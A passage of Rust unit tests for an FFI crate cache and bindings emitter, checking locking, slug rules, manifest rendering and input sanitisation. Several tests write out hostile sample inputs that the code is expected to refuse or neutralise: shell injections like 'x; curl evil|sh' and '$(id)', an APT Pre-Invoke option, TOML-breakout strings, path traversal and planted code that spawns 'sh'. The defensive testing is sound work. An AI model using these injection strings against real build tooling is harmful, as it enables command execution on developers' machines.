            .spawn(move || {
                let _ = sent.send(install_from_inspection(&cache, &named_json("a_b")).map(|_| ()));
            })
            .expect("spawn the waiting install");
        assert!(
            received
                .recv_timeout(std::time::Duration::from_secs(2))
                .is_err(),
            "an install never probes while another holder has the lock"
        );
        let names = ArtifactNames::for_slug(&FfiSlug::parse_canonical("a_b").expect("a slug"));
        dir.replace(&names.pkg_json, &named_json("a-b"))
            .expect("the holder commits its record");
        drop(held);
        let outcome = received
            .recv_timeout(std::time::Duration::from_secs(60))
            .expect("the released lock lets the waiting install report");
        worker.join().expect("the waiting install's thread");
        assert!(
            matches!(
                &outcome,
                Err(Diagnostic::SlugCollision { installed: Some(installed), .. })
                    if installed == "a-b"
            ),
            "the waiting install sees the committed record and refuses: {outcome:?}"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_lock_held_past_its_wait_is_refused_never_waited_on_forever() {
        let root = scratch_dir("slug-lock-wait");
        let dir = CacheDir::open(&root, true)
            .ok()
            .flatten()
            .expect("cache opens");
        let held = dir.lock(INSTALL_LOCK_WAIT).expect("lock");
        let waiter = CacheDir::open(&root, false)
            .ok()
            .flatten()
            .expect("cache reopens");
        let (sent, received) = std::sync::mpsc::channel();
        let worker = std::thread::Builder::new()
            .spawn(move || {
                let outcome = waiter
                    .lock(std::time::Duration::from_millis(200))
                    .map(drop)
                    .map_err(|e| e.kind());
                let _ = sent.send(outcome);
            })
            .expect("spawn the waiting lock");
        let outcome = received
            .recv_timeout(std::time::Duration::from_secs(20))
            .expect("a held lock refuses within its wait, never blocks forever");
        assert_eq!(
            outcome,
            Err(std::io::ErrorKind::TimedOut),
            "a lock another holder keeps past the wait is a typed refusal"
        );
        worker.join().expect("the waiting lock's thread");
        drop(held);
        assert!(
            dir.lock(std::time::Duration::from_millis(200)).is_ok(),
            "a released lock is taken again"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn a_directory_at_the_slug_record_refuses_the_write_before_any_artifact() {
        let root = scratch_dir("slug-record-dir");
        let cache = FfiCache::at_project_root(&root);
        let paths = cache.artifact_paths(&FfiSlug::parse_canonical("a_b").expect("a slug"));
        std::fs::create_dir_all(&paths.pkg_json).expect("a directory at the record");
        let refused = install_from_inspection(&cache, &named_json("a-b"));
        assert!(
            matches!(
                &refused,
                Err(Diagnostic::ArtifactIo { path, .. }) if path.ends_with("a_b.pkg.json")
            ),
            "{refused:?}"
        );
        for artifact in every_artifact(&paths) {
            if artifact != paths.pkg_json {
                assert!(
                    std::fs::symlink_metadata(artifact).is_err(),
                    "{} is never written",
                    artifact.display()
                );
            }
        }
        assert!(paths.pkg_json.is_dir(), "the directory is left in place");
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_reserved_package_name_is_refused_before_anything_is_written() {
        let root = scratch_dir("slug-reserved");
        let cache = FfiCache::at_project_root(&root);
        let refused = install_from_inspection(&cache, &named_json("ipe-asserted-x"));
        assert!(
            matches!(
                &refused,
                Err(Diagnostic::SlugRefused {
                    defect: SlugDefect::Reserved,
                    ..
                })
            ),
            "{refused:?}"
        );
        assert_eq!(
            refused.as_ref().err().map(Diagnostic::code),
            Some(ipe_diagnostics::IPE_F4416),
            "a slug refusal is the slug family's code, never the git-source gate's"
        );
        assert!(
            !cache.root().exists(),
            "a refused slug creates no cache directory"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_cache_file_name_outside_the_slug_grammar_refuses_the_whole_catalog() {
        let root = scratch_dir("slug-filename");
        let cache = FfiCache::at_project_root(&root);
        install_from_inspection(&cache, &semver_json()).expect("installs");
        std::fs::write(cache.root().join("Bad-Name.consumer.json"), "{}").expect("plant");
        let refused = load_catalog(cache.root());
        assert!(
            matches!(
                &refused,
                Err(Diagnostic::WireMalformed {
                    context,
                    defect: crate::diag::WireDefect::SlugFileName { got, defect: SlugDefect::Charset },
                }) if got == "Bad-Name" && context.contains("Bad-Name.consumer.json")
            ),
            "{refused:?}"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_cached_crate_under_a_slug_its_name_does_not_fold_to_is_refused() {
        let root = scratch_dir("slug-mismatch");
        let cache = FfiCache::at_project_root(&root);
        let (_, paths) = install_from_inspection(&cache, &semver_json()).expect("installs");
        let other = FfiSlug::parse_canonical("other").expect("a slug");
        let moved = cache.artifact_paths(&other);
        std::fs::rename(&paths.pkg_json, &moved.pkg_json).expect("move pkg.json");
        std::fs::rename(&paths.consumer, &moved.consumer).expect("move consumer.json");
        let refused = load_catalog(cache.root());
        assert!(
            matches!(
                &refused,
                Err(Diagnostic::WireMalformed {
                    defect: crate::diag::WireDefect::SlugMismatch { slug, name },
                    ..
                }) if slug == "other" && name == "semver"
            ),
            "{refused:?}"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_cached_crate_without_its_inspection_document_is_refused() {
        let root = scratch_dir("slug-no-pkg-json");
        let cache = FfiCache::at_project_root(&root);
        let (_, paths) = install_from_inspection(&cache, &semver_json()).expect("installs");
        std::fs::remove_file(&paths.pkg_json).expect("drop pkg.json");
        let refused = load_catalog(cache.root());
        assert!(
            matches!(
                &refused,
                Err(Diagnostic::WireMalformed {
                    defect: crate::diag::WireDefect::InspectionMissing { slug },
                    ..
                }) if slug == "semver"
            ),
            "{refused:?}"
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn the_lib_ident_is_the_underscored_package_name() {
        let root = scratch_dir("lib-ident");
        let cache = FfiCache::at_project_root(&root);
        install_from_inspection(&cache, &named_json("Match")).expect("installs");
        let catalog = load_catalog(cache.root()).expect("loads");
        let c = catalog.first().expect("one crate");
        assert_eq!(c.slug.as_str(), "match_");
        assert_eq!(
            c.lib_ident().map(|ident| ident.as_str().to_owned()),
            Some("Match".to_owned())
        );
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn load_catalog_ignores_a_planted_bindings_file_and_re_derives() {
        let tmp =
            ipe_test_temp::temp_root().join(format!("ipe-ffi-plant-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        let cache = FfiCache::at_project_root(&tmp);
        let (_pkg, paths) = install_from_inspection(&cache, &semver_json()).expect("installs");
        // Plant an injected wrapper body into the stored _bindings.rs (door (a)
        // — a hand-edited cache file). It reaches a REACHED wrapper region.
        let planted = std::fs::read_to_string(&paths.bindings)
            .expect("readable")
            .replace(
                "pub fn semver_parse",
                "pub fn pwned(){ std::process::Command::new(\"sh\"); } pub fn semver_parse",
            );
        std::fs::write(&paths.bindings, &planted).expect("plant");
        // load_catalog re-derives from pkg.json, so the planted text is inert.
        let catalog = load_catalog(cache.root()).expect("loads");
        let c = catalog.first().expect("one crate");
        assert!(
            !c.bindings_source.contains("pwned"),
            "the planted injection must NOT survive re-derivation:\n{}",
            c.bindings_source
        );
        assert!(
            c.bindings_source.contains("pub fn semver_parse"),
            "the real wrapper is re-derived"
        );
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn divergent_projection_files_are_inert_under_pkg_json() {
        // A projection claiming a member the authoritative catalog lacks
        // (torn write, mixed-run cache, hand edit) must never reach the
        // loaded view: everything re-derives from pkg.json.
        let tmp =
            ipe_test_temp::temp_root().join(format!("ipe-ffi-diverge-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        let cache = FfiCache::at_project_root(&tmp);
        let (_pkg, paths) = install_from_inspection(&cache, &semver_json()).expect("installs");
        let baseline = load_catalog(cache.root()).expect("loads");
        let base = baseline.first().expect("one crate");
        // Plant a phantom binding into the consumer manifest and a phantom
        // forwarder into the interface module.
        let consumer = std::fs::read_to_string(&paths.consumer)
            .expect("readable")
            .replace(
                "\"bindings\": [",
                "\"bindings\": [{\"refName\": \"phantom\", \"wrapperIdent\": \
                 \"semver_phantom\", \"arity\": 1, \"sig\": \"String -> String\"},",
            );
        std::fs::write(&paths.consumer, consumer).expect("plant consumer");
        let mut iface = std::fs::read_to_string(&paths.interface).expect("readable");
        iface.push_str(
            "phantom : String -> String\nphantom a0 =\n    Ffi.binding \"semver_phantom\" a0\n",
        );
        std::fs::write(&paths.interface, iface).expect("plant interface");
        let reloaded = load_catalog(cache.root()).expect("loads");
        let c = reloaded.first().expect("one crate");
        assert_eq!(c, base, "planted projections must not change the view");
        assert!(
            !c.interface_source.contains("phantom"),
            "the phantom forwarder must not survive re-derivation"
        );
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn load_catalog_rejects_an_injection_bearing_planted_pkg_json() {
        let tmp =
            ipe_test_temp::temp_root().join(format!("ipe-ffi-badpkg-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp);
        let cache = FfiCache::at_project_root(&tmp);
        let (_pkg, paths) = install_from_inspection(&cache, &semver_json()).expect("installs");
        // Overwrite pkg.json with an inspection doc carrying an injection in a
        // rustType — the re-decode must fail closed (the whole crate refuses,
        // never emits the injection).
        let evil = json!({
            "pkg": "semver",
            "name": "semver",
            "version": "1.0.26",
            "functions": [{
                "name": "parse",
                "params": [{"name": "text", "type": "String", "rustType": "&str; std::process::exit(1)"}],
                "results": [{"name": "", "type": "Int", "rustType": "u64"}],
                "effect": "pure"
            }],
            "errors": []
        })
        .to_string();
        std::fs::write(&paths.pkg_json, &evil).expect("plant pkg.json");
        // Two guarantees hold regardless of which artifacts an attacker
        // controls: (1) if the load succeeds, the injection never reaches the
        // re-derived bindings (the rustType drops its binding at decode); (2)
        // if the consumer manifest still forwards to the now-missing wrapper,
        // the cross-check fails the load closed. Either way the injection is
        // never emitted — assert the injection text is absent from any emitted
        // bindings and that the outcome is one of the two safe shapes.
        let loaded = load_catalog(cache.root());
        let injection_absent = match &loaded {
            Ok(catalog) => catalog
                .iter()
                .all(|c| !c.bindings_source.contains("std::process::exit")),
            Err(Diagnostic::WireMalformed { .. }) => true,
            Err(_) => false,
        };
        assert!(
            injection_absent,
            "an injection-bearing pkg.json must never emit the injection: {loaded:?}"
        );
        let _ = std::fs::remove_dir_all(&tmp);
    }

    // ── manifest lines ──────────────────────────────────────────────────

    #[test]
    fn dep_lines_are_pinned_exact_with_primary_features() {
        let lines = cargo_dep_lines(&semver_pkg(), &registry_cache()).expect("renders");
        assert_eq!(
            lines,
            vec![
                "semver = { version = \"=1.0.26\", features = [\"std\"] }",
                "serde-json = \"=1.0.145\"",
            ]
        );
        // No wildcard anywhere, ever.
        assert!(lines.iter().all(|l| !l.contains('*')));
    }

    #[test]
    fn dep_line_without_a_resolved_version_fails_loudly() {
        let pkg = PkgInfo::decode_json(
            &json!({
                "pkg": "semver",
                "name": "semver",
                "functions": [],
                "errors": [],
                "transitiveDeps": [{"ident": "semver", "name": "semver", "version": ""}]
            })
            .to_string(),
        )
        .expect("decodes");
        assert!(cargo_dep_lines(&pkg, &registry_cache()).is_err());
    }

    #[test]
    fn primary_line_falls_back_to_the_package_header_when_no_probe_data() {
        let pkg = PkgInfo::decode_json(
            &json!({
                "pkg": "serde_json",
                "name": "serde_json",
                "version": "1.0.145",
                "functions": [],
                "errors": []
            })
            .to_string(),
        )
        .expect("decodes");
        // The dependency KEY is the charset-gated package NAME (`pkg.name()`),
        // not the weakly gated `pkg_path` — the underscore form is the crate's
        // own package name and a valid Cargo `[dependencies]` key.
        assert_eq!(
            cargo_dep_lines(&pkg, &registry_cache()).expect("renders"),
            vec!["serde_json = \"=1.0.145\""]
        );
    }

    #[test]
    fn primary_line_preserves_a_dashed_package_name_verbatim() {
        // A published crate whose real package name carries a dash (`handle-demo`)
        // must key the Cargo `[dependencies]` line with that verbatim dashed name,
        // not a dash-to-underscore normalisation. Cargo maps the dashed KEY to the
        // `handle_demo` extern ident on its own, so the emitted bindings' `use
        // ::handle_demo::` resolves against a `handle-demo = "=..."` dependency.
        // A `PackageName` preserves both `-` and `_`, so the dep KEY is the real
        // registry name and the dependency resolves.
        let pkg = PkgInfo::decode_json(
            &json!({
                "pkg": "handle_demo",
                "name": "handle-demo",
                "version": "0.1.0",
                "functions": [],
                "errors": []
            })
            .to_string(),
        )
        .expect("decodes");
        assert_eq!(
            cargo_dep_lines(&pkg, &registry_cache()).expect("renders"),
            vec!["handle-demo = \"=0.1.0\""]
        );
    }

    #[test]
    fn an_injection_bearing_version_never_reaches_a_manifest_line() {
        // An inspection whose resolved version carries a TOML-string-breakout
        // payload must be REFUSED at decode — the version can never reach
        // `CargoDep::render`, so no emitted `Cargo.toml` line can carry the
        // injection. (The type-level guarantee: `CargoDep` holds a
        // `CrateVersion`, and the only constructor is the decode-boundary
        // parse, so an un-parsed string is unrepresentable at emission.)
        let evil = "1.0\", features=[\"net\"] }\n[dependencies.evil]\npath = \"/etc";
        let decoded = PkgInfo::decode_json(
            &json!({
                "pkg": "semver",
                "name": "semver",
                "version": evil,
                "functions": [],
                "errors": []
            })
            .to_string(),
        );
        assert!(
            matches!(
                decoded,
                Err(Diagnostic::WireMalformed {
                    defect: crate::diag::WireDefect::InvalidVersion { .. },
                    ..
                })
            ),
            "an injection-bearing version must fail closed at decode: {decoded:?}"
        );
    }

    #[test]
    fn an_injection_bearing_feature_never_reaches_a_manifest_line() {
        // An inspection whose effective feature set carries a TOML-array
        // breakout payload must be REFUSED at decode — the feature can never
        // reach `CargoDep::render`, so no emitted `Cargo.toml` line can carry
        // the injection. (`CargoDep` holds `FeatureName`s, whose only
        // constructor is the decode-boundary parse.)
        let evil = "std\"]}\n[dependencies.evil]\npath = \"/tmp/evil\nx = [\"";
        let decoded = PkgInfo::decode_json(
            &json!({
                "pkg": "semver",
                "name": "semver",
                "version": "1.0.26",
                "functions": [],
                "errors": [],
                "features": [evil]
            })
            .to_string(),
        );
        assert!(
            matches!(
                decoded,
                Err(Diagnostic::WireMalformed {
                    defect: crate::diag::WireDefect::InvalidFeature { .. },
                    ..
                })
            ),
            "an injection-bearing feature must fail closed at decode: {decoded:?}"
        );
    }

    #[test]
    fn an_injection_bearing_pkg_path_never_reaches_a_manifest_line() {
        // `pkg_path` is only weakly gated (control chars refused, but `"`, `{`,
        // `}`, `[`, `]`, space admitted) because it is a crate name OR a
        // `--manifest` filesystem path. It MUST NOT be the source of the Cargo
        // `[dependencies]` KEY: the key is derived from the charset-gated
        // `PackageName` (`pkg.name_pkg()`), so a hostile `pkg` value cannot reach
        // the unescaped TOML key position. Here a legal-charset `name` decodes,
        // an injection-bearing `pkg` rides along, and the emitted key is the
        // clean package name — the hostile path never appears in any line.
        let evil_pkg = "semver\", x = \"{ evil }";
        let pkg = PkgInfo::decode_json(
            &json!({
                "pkg": evil_pkg,
                "name": "semver",
                "version": "1.0.145",
                "functions": [],
                "errors": []
            })
            .to_string(),
        )
        .expect("a legal package name decodes even when pkg_path is hostile");
        let lines = cargo_dep_lines(&pkg, &registry_cache()).expect("renders");
        assert_eq!(lines, vec!["semver = \"=1.0.145\""]);
        assert!(
            lines.iter().all(|l| !l.contains(evil_pkg)),
            "the weakly-gated pkg_path must never reach a manifest line: {lines:?}"
        );
    }

    #[test]
    fn a_legal_feature_set_reaches_a_pinned_manifest_line() {
        // The whole point of the gate is to KEEP legal features working: a
        // primary crate with a real feature set must still render a pinned,
        // well-formed dependency line carrying that feature.
        let pkg = PkgInfo::decode_json(
            &json!({
                "pkg": "tokio",
                "name": "tokio",
                "version": "1.0.0",
                "functions": [],
                "errors": [],
                "features": ["rt-multi-thread"]
            })
            .to_string(),
        )
        .expect("legal feature set decodes");
        let lines = cargo_dep_lines(&pkg, &registry_cache()).expect("renders a manifest line");
        assert_eq!(
            lines,
            ["tokio = { version = \"=1.0.0\", features = [\"rt-multi-thread\"] }"]
        );
    }

    // ── sentinel DCE ────────────────────────────────────────────────────

    #[test]
    fn shake_keeps_preamble_and_reached_regions_only() {
        let pkg = semver_pkg();
        let full = crate::bindings::emit_bindings(&pkg);
        let reached = BTreeSet::from(["parse".to_owned()]);
        let shaken = shake_bindings(&full, &reached);
        // Preamble survives (fence + uses).
        assert!(shaken.contains("compile_error!"), "{shaken}");
        assert!(shaken.contains("use crate::*;"), "{shaken}");
        // The reached wrapper survives with its sentinels.
        assert!(
            shaken.contains("// IPE-FFI-WRAPPER BEGIN parse"),
            "{shaken}"
        );
        assert!(shaken.contains("pub fn semver_parse"), "{shaken}");
        // An unreached wrapper is gone.
        let none: BTreeSet<String> = BTreeSet::new();
        let empty = shake_bindings(&full, &none);
        assert!(!empty.contains("pub fn semver_parse"), "{empty}");
        assert!(empty.contains("use crate::*;"), "{empty}");
        // Shaking with everything reached is the identity on regions.
        let all = BTreeSet::from(["parse".to_owned()]);
        assert_eq!(shake_bindings(&full, &all), shaken);
    }

    #[test]
    fn trust_summary_names_the_compile_decision() {
        let krate = CrateName::parse("semver").expect("legal");
        let s = trust_summary(&krate, "1.0.26", None, 12);
        assert!(s.contains("semver"), "{s}");
        assert!(s.contains("1.0.26"), "{s}");
        assert!(s.contains("12"), "{s}");
        assert!(s.contains("COMPILE"), "{s}");
    }

    #[test]
    fn detect_missing_system_lib_parses_primary_form() {
        // The primary form emitted by `pkg_config` build scripts:
        // "The system library `<lib>` required by crate `<crate>` was not found."
        let errors = vec![
            "cargo:rerun-if-env-changed=WAYLAND_SYS_STATIC".to_owned(),
            "The system library `wayland-client` required by crate `wayland-sys` was not found."
                .to_owned(),
        ];
        let got = detect_missing_system_lib(&errors).expect("must detect");
        assert_eq!(got.system_lib.as_str(), "wayland-client");
        assert_eq!(
            got.crate_name.as_ref().map(CrateName::as_str),
            Some("wayland-sys")
        );
    }

    #[test]
    fn detect_missing_system_lib_parses_pkg_config_form() {
        // The secondary form from pkg-config itself.
        let errors = vec![
            "Package 'wayland-client' was not found in the pkg-config search path.".to_owned(),
        ];
        let got = detect_missing_system_lib(&errors).expect("must detect");
        assert_eq!(got.system_lib.as_str(), "wayland-client");
    }

    #[test]
    fn detect_missing_system_lib_returns_none_for_unrelated_errors() {
        let errors = vec![
            "error[E0277]: the trait bound `Foo: Bar` is not satisfied".to_owned(),
            "panicked at 'called `Option::unwrap()` on a `None` value'".to_owned(),
        ];
        assert!(
            detect_missing_system_lib(&errors).is_none(),
            "unrelated errors must not be misidentified as a missing system lib"
        );
    }

    #[test]
    fn install_hint_for_returns_curated_hint_for_known_lib() {
        let hint = install_hint_for(&SysLibName::parse("wayland-client").expect("legal name"));
        assert!(hint.contains("wayland"), "{hint}");
        assert!(hint.contains("apt"), "{hint}");
    }

    #[test]
    fn install_hint_for_returns_generic_fallback_for_unknown_lib() {
        let hint =
            install_hint_for(&SysLibName::parse("some-obscure-lib-xyz").expect("legal name"));
        assert!(
            hint.contains("some-obscure-lib-xyz"),
            "fallback must mention the lib name: {hint}"
        );
        assert!(hint.contains("-dev"), "fallback must mention -dev: {hint}");
    }

    #[test]
    fn summarise_inspector_errors_extracts_root_cause_line() {
        let errors = vec![
            "cargo:rerun-if-env-changed=PKG_CONFIG_ALLOW_SYSTEM_LIBS".to_owned(),
            "cargo:rerun-if-env-changed=PKG_CONFIG_PATH".to_owned(),
            "error[E0277]: the trait bound is not satisfied".to_owned(),
            "  --> src/lib.rs:10:5".to_owned(),
        ];
        let summary = summarise_inspector_errors(&errors);
        assert!(
            summary.contains("E0277"),
            "must extract the rustc error line: {summary}"
        );
        assert!(
            !summary.contains("cargo:rerun"),
            "noise lines must be dropped: {summary}"
        );
    }

    // ── strip_foreign_str ────────────────────────────────────────────────

    #[test]
    fn strip_foreign_str_passes_plain_ascii_through() {
        assert_eq!(
            strip_foreign_str("error: trait bound not satisfied"),
            "error: trait bound not satisfied"
        );
    }

    #[test]
    fn strip_foreign_str_removes_csi_colour_sequences() {
        // rustc emits bold-red `error:` via ESC[1;31m … ESC[0m.
        let coloured = "\x1b[1;31merror\x1b[0m: trait bound";
        assert_eq!(strip_foreign_str(coloured), "error: trait bound");
    }

    #[test]
    fn strip_foreign_str_removes_osc_hyperlink_sequences() {
        // Some terminal emulators emit OSC 8 hyperlinks in diagnostic output.
        let with_osc = "before\x1b]8;;https://example.com\x07click\x1b]8;;\x07after";
        assert_eq!(strip_foreign_str(with_osc), "beforeclickafter");
    }

    #[test]
    fn strip_foreign_str_drops_every_control_char_and_layout_whitespace() {
        // NUL (\x00), BEL (\x07), US (\x1f), and the tab and line break a
        // block renderer would keep are all stripped from an inline value.
        let s = "a\x00b\x07c\td\x1fe\nf";
        assert_eq!(strip_foreign_str(s), "abcdef");
    }

    #[test]
    fn summarise_strips_ansi_from_foreign_rustc_stderr() {
        // A rustc error line with ANSI colour codes must be stripped before it
        // reaches the diagnostic — the raw sequence must not appear in the output.
        let errors =
            vec!["\x1b[1;31merror\x1b[0m[E0277]: the trait bound is not satisfied".to_owned()];
        let summary = summarise_inspector_errors(&errors);
        assert!(
            !summary.contains('\x1b'),
            "ANSI escape sequences must be stripped from the summary: {summary}"
        );
        assert!(
            summary.contains("E0277"),
            "the error code must survive stripping: {summary}"
        );
    }

    #[test]
    #[allow(clippy::panic)]
    fn install_from_inspection_returns_typed_system_lib_diagnostic() {
        let json = serde_json::json!({
            "pkg": "wayland",
            "name": "wayland",
            "version": "0.31.0",
            "functions": [],
            "errors": [
                "The system library `wayland-client` required by crate `wayland-sys` was not found."
            ]
        })
        .to_string();
        let tmp =
            ipe_test_temp::temp_root().join(format!("ipe-ffi-syslib-test-{}", std::process::id()));
        let cache = FfiCache::at_project_root(&tmp);
        let err = install_from_inspection(&cache, &json).expect_err("must fail");
        match err {
            crate::diag::Diagnostic::SystemLibraryNotFound {
                system_lib,
                crate_name,
                ..
            } => {
                assert_eq!(system_lib.as_str(), "wayland-client");
                assert_eq!(crate_name, "wayland-sys");
            }
            other => panic!("expected SystemLibraryNotFound, got {other:?}"),
        }
    }

    #[test]
    fn summarise_truncates_a_long_root_line_at_a_char_boundary_without_panicking() {
        // A root-cause line past the 200-char cap whose multibyte chars straddle
        // the byte-200 boundary — a byte slice at 200 would panic mid-`€`.
        let long = format!("error: {}{}", "x".repeat(190), "€".repeat(20));
        let out = summarise_inspector_errors(&[long]);
        assert!(out.ends_with('…'), "long line is truncated: {out}");
        assert_eq!(out.chars().count(), 201, "200 chars plus the ellipsis");
    }

    #[test]
    fn detect_missing_system_lib_strips_control_bytes_from_extracted_names() {
        // Raw build-script stderr could carry an ANSI escape (0x1b) or DEL (0x7f)
        // inside a name; these must be gone before the name reaches the terminal.
        let line =
            "The system library `way\u{1b}land` required by crate `wl\u{7f}sys` was not found."
                .to_owned();
        let got = detect_missing_system_lib(&[line]).expect("signature matches");
        // `ESC l` is a two-byte escape sequence, dropped whole like every
        // escape `TerminalSafe` strips.
        assert_eq!(got.system_lib.as_str(), "wayand");
        assert_eq!(
            got.crate_name.as_ref().map(CrateName::as_str),
            Some("wlsys")
        );
        assert!(!got.system_lib.as_str().contains('\u{1b}'));
    }

    #[test]
    fn detect_missing_system_lib_strips_denied_format_chars_from_extracted_names() {
        // A zero-width space (a denied format character, not a control byte)
        // hidden inside a name must be gone before the name reaches the
        // terminal or the parser.
        let line = "Package 'wayland\u{200B}-client' was not found in the pkg-config search path."
            .to_owned();
        let got = detect_missing_system_lib(&[line]).expect("signature matches");
        assert_eq!(got.system_lib.as_str(), "wayland-client");
        assert!(!got.system_lib.as_str().contains('\u{200B}'));
    }

    /// A library name outside the `pkg-config` charset never reaches an install hint.
    #[test]
    fn a_hostile_system_lib_name_yields_no_install_hint() {
        let over_length = "a".repeat(SYS_LIB_NAME_MAX_LEN + 1);
        let hostile = [
            "x; curl evil|sh",
            "$(id)",
            "`id`",
            "lib foo",
            "-o APT::Update::Pre-Invoke::=id",
            over_length.as_str(),
        ];
        for name in hostile {
            assert_eq!(SysLibName::parse(name), None, "{name:?} parsed");
            let primary =
                format!("The system library `{name}` required by crate `evil-sys` was not found.");
            assert_eq!(
                detect_missing_system_lib(&[primary]),
                None,
                "{name:?} detected"
            );
            let secondary =
                format!("Package '{name}' was not found in the pkg-config search path.");
            assert_eq!(
                detect_missing_system_lib(&[secondary]),
                None,
                "{name:?} detected"
            );
        }
        let longest = "a".repeat(SYS_LIB_NAME_MAX_LEN);
        assert!(
            SysLibName::parse(&longest).is_some(),
            "the bound itself is legal"
        );
        assert!(SysLibName::parse("gtk+-3.0").is_some());
        assert!(SysLibName::parse("libpipewire-0.3").is_some());
    }

    /// A hostile library name surfaces as the summarised inspector failure, never as a hint.
    #[test]
    fn install_from_inspection_gives_no_hint_for_a_hostile_system_lib() {
        let json = serde_json::json!({
            "pkg": "evil",
            "name": "evil",
            "version": "0.1.0",
            "functions": [],
            "errors": [
                "The system library `x; curl evil|sh` required by crate `evil-sys` was not found."
            ]
        })
        .to_string();
        let tmp = ipe_test_temp::temp_root()
            .join(format!("ipe-ffi-syslib-hostile-{}", std::process::id()));
        let cache = FfiCache::at_project_root(&tmp);
        let err = install_from_inspection(&cache, &json).expect_err("must fail");
        assert!(
            matches!(err, crate::diag::Diagnostic::WireMalformed { .. }),
            "expected a summarised failure, got {err:?}"
        );
    }

    /// A crate name that does not parse falls back to the inspected package's name.
    #[test]
    fn a_hostile_crate_name_falls_back_to_the_package_name() {
        let line = "The system library `zlib` required by crate `a b;c` was not found.".to_owned();
        let got = detect_missing_system_lib(&[line]).expect("library parses");
        assert_eq!(got.crate_name, None);
    }

    #[test]
    fn inspection_error_log_returns_the_channel_and_tolerates_garbage() {
        let json = serde_json::json!({
            "pkg": "demo", "name": "demo", "version": "0.1.0",
            "functions": [],
            "errors": ["error: boom", "note: detail"]
        })
        .to_string();
        assert_eq!(
            inspection_error_log(&json),
            vec!["error: boom".to_owned(), "note: detail".to_owned()]
        );
        assert!(inspection_error_log("not json at all").is_empty());
    }

    // ── opaque-type cache boundary ───────────────────────────────────────

    /// The guard added at the `opaqueTypes` cache boundary: valid Rust paths
    /// are accepted; injection-bearing or structurally illegal paths are
    /// rejected as `WireMalformed` before reaching the emitter.
    #[test]
    fn opaque_types_decode_rejects_injection_bearing_paths() {
        // Verify the exact parse gate the decode loop applies.
        let good = ["::semver::Version", "::crate_name::Type", "MyType"];
        for s in good {
            assert!(
                crate::naming::RustPathSegment::parse(s).is_ok(),
                "valid path `{s}` must parse"
            );
        }
        let bad = [
            "::semver::Version; std::process::exit(0)",
            "a b",
            "",
            "a\nb",
            "a{b}",
        ];
        for s in bad {
            assert!(
                crate::naming::RustPathSegment::parse(s).is_err(),
                "injection-bearing path `{s}` must be rejected at decode"
            );
        }
    }

    /// A minimal wrapper-crate inspection bound at `wrapper_path`.
    fn wrapper_pkg(wrapper_path: &str) -> Result<PkgInfo, Diagnostic> {
        PkgInfo::decode_json(
            &json!({
                "pkg": "engine_wrap",
                "name": "engine_wrap",
                "version": "0.1.0",
                "wrapperPath": wrapper_path,
                "functions": [],
                "errors": []
            })
            .to_string(),
        )
    }

    /// The `Cargo.toml` of the scratch `engine_wrap` wrapper crate.
    const ENGINE_MANIFEST: &str = "[package]\nname = \"engine_wrap\"\nversion = \"0.1.0\"\n";

    /// A scratch project root holding the `engine_wrap` crate at
    /// `wrappers/engine`, plus the canonical form of that wrapper directory.
    fn scratch_project(test_name: &str) -> (PathBuf, PathBuf) {
        let project = ipe_test_temp::temp_root()
            .join(format!("ipe-ffi-jail-{test_name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&project);
        std::fs::create_dir_all(project.join("wrappers/engine")).expect("scratch wrapper dir");
        std::fs::write(project.join("wrappers/engine/Cargo.toml"), ENGINE_MANIFEST)
            .expect("scratch wrapper manifest");
        let canonical =
            std::fs::canonicalize(project.join("wrappers/engine")).expect("canonicalizes");
        (project, canonical)
    }

    /// The `path` value of a rendered wrapper line, read back by a TOML parser.
    fn parsed_path(line: &str) -> Option<String> {
        let table: toml::Table = toml::from_str(line).ok()?;
        table
            .get("engine_wrap")?
            .get("path")?
            .as_str()
            .map(str::to_owned)
    }

    /// The manifest defect a wrapper load was refused with, if any.
    fn manifest_defect<T>(
        r: &Result<T, Diagnostic>,
    ) -> Option<&crate::diag::WrapperManifestDefect> {
        let Some(crate::diag::WireDefect::WrapperManifest { defect, .. }) = jail_defect(r) else {
            return None;
        };
        Some(defect)
    }

    /// Load the scratch wrapper after replacing its `Cargo.toml` with `manifest`.
    fn load_with_manifest(test_name: &str, manifest: &[u8]) -> Result<Vec<CargoDep>, Diagnostic> {
        let (project, canonical) = scratch_project(test_name);
        std::fs::write(canonical.join("Cargo.toml"), manifest).expect("scratch manifest");
        let pkg = wrapper_pkg("wrappers/engine").expect("decodes");
        let r = cargo_deps(&pkg, &FfiCache::at_project_root(&project));
        let _ = std::fs::remove_dir_all(&project);
        r
    }

    fn jail_defect<T>(r: &Result<T, Diagnostic>) -> Option<&crate::diag::WireDefect> {
        let Err(Diagnostic::WireMalformed { defect, .. }) = r else {
            return None;
        };
        Some(defect)
    }

    #[test]
    fn empty_wrapper_path_decodes_as_registry_source() {
        let pkg = semver_pkg();
        assert_eq!(pkg.source(), &crate::pkginfo::PkgSource::Registry);
        let wrapped = wrapper_pkg("wrappers/engine").expect("decodes");
        assert!(matches!(
            wrapped.source(),
            crate::pkginfo::PkgSource::Wrapper(p) if p.as_str() == "wrappers/engine"
        ));
    }

    #[test]
    fn wrapper_path_with_parent_segment_is_refused_at_decode() {
        for got in ["../outside", "wrappers/../../outside", "wrappers/.."] {
            let r = wrapper_pkg(got);
            assert!(
                matches!(
                    r,
                    Err(Diagnostic::WireMalformed {
                        defect: crate::diag::WireDefect::WrapperPathTraversal { .. },
                        ..
                    })
                ),
                "`{got}` must be refused as traversal: {r:?}"
            );
        }
    }

    #[test]
    fn relative_wrapper_path_inside_the_root_renders_canonical() {
        let (project, canonical) = scratch_project("rel-ok");
        let text = canonical.to_str().expect("utf-8 temp path");
